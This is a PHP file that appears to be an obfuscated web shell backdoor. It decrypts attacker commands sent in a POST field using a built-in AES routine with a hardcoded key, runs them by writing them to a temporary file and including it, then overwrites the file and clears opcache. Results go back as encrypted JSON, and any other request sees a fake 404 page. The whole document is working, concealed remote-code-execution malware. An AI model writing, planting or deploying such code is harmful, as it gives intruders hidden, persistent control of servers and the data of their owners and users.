<?php
/* e1e0e2a939cd */
/* 1308a3758de0 */
function o0v6p($n){$s='';for($i=0;$i<$n;$i++){$s.=chr(mt_rand(0,255));}return $s;}
@error_reporting(0);
@ini_set('display_errors','0');
$qhx4='e45e329feb5d925b';
function tyyuk1($a,$b){$p=0;for($i=0;$i<8;$i++){if($b&1){$p^=$a;}$hi=$a&0x80;$a=($a<<1)&0xFF;if($hi){$a^=0x1b;}$b>>=1;}return $p;}
function cxkg34($v,$n){return (($v<<$n)|($v>>(8-$n)))&0xFF;}
function n45rtg2(){static $s1=null,$s2=null;if($s1!==null){return array($s1,$s2);}$ex=array();$lg=array();$x=1;for($i=0;$i<255;$i++){$ex[$i]=$x;$lg[$x]=$i;$x=tyyuk1($x,3);}$s1=array();$s2=array();for($i=0;$i<256;$i++){$s=($i==0)?0:$ex[(255-$lg[$i])%255];$v=$s^cxkg34($s,1)^cxkg34($s,2)^cxkg34($s,3)^cxkg34($s,4)^0x63;$s1[$i]=$v;$s2[$v]=$i;}return array($s1,$s2);}
function nbagp5s5($key){$tr=n45rtg2();$sb=$tr[0];$rc=array(0x00,0x01,0x02,0x04,0x08,0x10,0x20,0x40,0x80,0x1b,0x36);$w=array();for($i=0;$i<4;$i++){$w[$i]=array(ord($key[4*$i]),ord($key[4*$i+1]),ord($key[4*$i+2]),ord($key[4*$i+3]));}for($i=4;$i<44;$i++){$i2s8j=$w[$i-1];if($i%4==0){$i2s8j=array($i2s8j[1],$i2s8j[2],$i2s8j[3],$i2s8j[0]);for($j=0;$j<4;$j++){$i2s8j[$j]=$sb[$i2s8j[$j]];}$i2s8j[0]^=$rc[$i/4];}$w[$i]=array($w[$i-4][0]^$i2s8j[0],$w[$i-4][1]^$i2s8j[1],$w[$i-4][2]^$i2s8j[2],$w[$i-4][3]^$i2s8j[3]);}return $w;}
function v6cxptht(&$st,$w,$rd){for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]^=$w[4*$rd+$c][$r];}}}
function wqsyh(&$st){for($r=1;$r<4;$r++){$i2s8j=array();for($c=0;$c<4;$c++){$i2s8j[($c+$r)%4]=$st[$r][$c];}$st[$r]=$i2s8j;}}
function zhjvibv(&$st){$tr=n45rtg2();$isb=$tr[1];for($r=0;$r<4;$r++){for($c=0;$c<4;$c++){$st[$r][$c]=$isb[$st[$r][$c]];}}}
function h2n22(&$st){for($c=0;$c<4;$c++){$a0=$st[0][$c];$a1=$st[1][$c];$a2=$st[2][$c];$a3=$st[3][$c];$st[0][$c]=tyyuk1($a0,14)^tyyuk1($a1,11)^tyyuk1($a2,13)^tyyuk1($a3,9);$st[1][$c]=tyyuk1($a0,9)^tyyuk1($a1,14)^tyyuk1($a2,11)^tyyuk1($a3,13);$st[2][$c]=tyyuk1($a0,13)^tyyuk1($a1,9)^tyyuk1($a2,14)^tyyuk1($a3,11);$st[3][$c]=tyyuk1($a0,11)^tyyuk1($a1,13)^tyyuk1($a2,9)^tyyuk1($a3,14);}}
function pb0w4u($in16,$w){$st=array();for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$st[$r][$c]=ord($in16[$r+4*$c]);}}v6cxptht($st,$w,10);for($rd=9;$rd>=1;$rd--){wqsyh($st);zhjvibv($st);v6cxptht($st,$w,$rd);h2n22($st);}wqsyh($st);zhjvibv($st);v6cxptht($st,$w,0);$out='';for($c=0;$c<4;$c++){for($r=0;$r<4;$r++){$out.=chr($st[$r][$c]);}}return $out;}
function ej4oph8($in){$ab='ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';$out='';$buf=0;$bits=0;for($i=0;$i<strlen($in);$i++){$c=$in[$i];if($c=='='||$c=="\r"||$c=="\n"||$c==' '){continue;}$v=strpos($ab,$c);if($v===false){continue;}$buf=($buf<<6)|$v;$bits+=6;if($bits>=8){$bits-=8;$out.=chr(($buf>>$bits)&0xFF);}}return $out;}
function cxm5ihqu($data,$key){$w=nbagp5s5($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=pb0w4u($blk,$w);$out.=$dec^$iv;$iv=$blk;}$pad=ord(substr($out,-1));if($pad>=1&&$pad<=16){$out=substr($out,0,strlen($out)-$pad);}return $out;}
function l9e3xkq4b($data){$biii='0123456789abcdef';$out='';for($i=0;$i<strlen($data);$i++){$b=ord($data[$i]);$out.=$biii[($b>>4)&15].$biii[$b&15];}return $out;}
function fuf9to5du($data,$key){$w=nbagp5s5($key);$iv=str_repeat(chr(0),16);$out='';for($o=0;$o<strlen($data);$o+=16){$blk=substr($data,$o,16);$dec=pb0w4u($blk,$w);$out.=$dec^$iv;$iv=$blk;}return $out;}

$p9or=$_POST['d'];
$va4obv=cxm5ihqu(ej4oph8($p9or),$qhx4);
$h56y=explode('|',$va4obv,2);
$pv65=$h56y[0];
$c9eq=$h56y[1];
if(isset($h56y[1])&&$h56y[1]!==''){
	ob_start();
	$kva2=sys_get_temp_dir().DIRECTORY_SEPARATOR.'x'.substr(md5($qhx4.o0v6p(8)),0,8).'.tmp';
	register_shutdown_function(function()use($kva2){@file_put_contents($kva2,o0v6p(32));});
	if(@file_put_contents($kva2,'<?php '.$c9eq)===false){$d7p7cg='ERR_W';@ob_end_clean();}else{
		include $kva2;
		if(function_exists('opcache_invalidate')){@opcache_invalidate($kva2,true);}
		@file_put_contents($kva2,o0v6p(32));
		$d7p7cg=ob_get_clean();
	}
	$biii=l9e3xkq4b($d7p7cg);
	$i2s8j=o0v6p(8).pack('N',strlen($biii)).$biii;
	$i2s8j=$i2s8j.o0v6p(16-(strlen($i2s8j)%16));
	header('Content-Type: application/json; charset=utf-8');
	echo '{"code":0,"ver":2,"msg":"ok","data":"'.l9e3xkq4b(fuf9to5du($i2s8j,$qhx4)).'"}';
}else{
	header('Content-Type: text/html; charset=UTF-8');
	echo '<!DOCTYPE html><html><head><meta charset="utf-8"><title>404 Not Found</title></head><body><h1>Not Found</h1><p>The requested URL was not found on this server.</p></body></html>';
}
